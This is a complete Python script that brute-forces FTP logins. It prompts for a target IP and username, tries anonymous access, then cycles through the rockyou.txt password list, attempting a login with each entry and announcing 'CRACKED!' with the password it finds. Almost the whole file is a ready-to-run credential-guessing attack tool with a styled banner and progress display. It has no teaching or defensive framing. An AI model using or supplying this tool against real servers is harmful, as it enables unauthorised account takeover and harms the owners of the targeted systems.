import ftplib
import time
import sys
import itertools

# ANSI colors (work in most Linux/macOS terminals)
R = '\033[91m'   # red
G = '\033[92m'   # green
Y = '\033[93m'   # yellow
B = '\033[94m'   # blue
M = '\033[95m'   # magenta
C = '\033[96m'   # cyan
W = '\033[97m'   # white
RESET = '\033[0m'
BOLD = '\033[1m'

SPINNER = itertools.cycle(['⠋', '⠙', '⠹', '⠸', '⠼', '⠴', '⠦', '⠧', '⠇', '⠏'])

login = False
wordlist = ('/home/jungl3master/Downloads/rockyou.txt') #change to your own wordlist

ftp_ip = input('Enter the FTP IP: ')
username = input('Enter the username: ')

print(f"""
{C}{BOLD}  ╔═══════════════════════════════════════════╗
  ║   ███████╗████████╗██████╗                ║
  ║   ██╔════╝╚══██╔══╝██╔══██╗               ║
  ║   █████╗     ██║   ██████╔╝               ║
  ║   ██╔══╝     ██║   ██╔═══╝                ║
  ║   ██║        ██║   ██║                    ║
  ║   ╚═╝        ╚═╝   ╚═╝    BRUTE FORCE     ║
  ╚═══════════════════════════════════════════╝{RESET}
{Y}  [*] Target: {W}{ftp_ip}{Y}  |  User: {W}{username}{RESET}
""")

try:
    ftp = ftplib.FTP(ftp_ip)
    print(f'  {Y}[~] Attempting anonymous login...{RESET}')
    ftp.login('anonymous', '')
    print(f'\n  {G}{BOLD}[✓] Anonymous login successful!{RESET} {G}No password required.{RESET}\n')
    sys.exit(0)
except Exception:
    print(f'  {R}[✗] Anonymous login failed{RESET}')
    time.sleep(1)

print(f'\n  {M}[▶] Loading wordlist and starting brute force...{RESET}\n')

attempts = 0
with open(wordlist, 'r') as f:
    for line in f:
        attempts += 1
        spin = next(SPINNER)
        # Live line: spinner + attempts + scanning bar
        bar_len = 20
        filled = min(attempts % (bar_len * 10) // 10, bar_len)
        bar = '█' * filled + '░' * (bar_len - filled)
        print(f'\r  {C}{spin}{RESET} Attempts: {BOLD}{attempts}{RESET}  {M}[{bar}]{RESET} ', end='', flush=True)
        try:
            ftp = ftplib.FTP(ftp_ip)
            ftp.login(username, line.strip())
            print()
            print(f'\n  {G}{BOLD}[✓] CRACKED!{RESET} {G}Password: {line.strip()}{RESET}')
            print(f'  {G}  Attempts used: {attempts}{RESET}\n')
            login = True
            break
        except:
            time.sleep(1)
            continue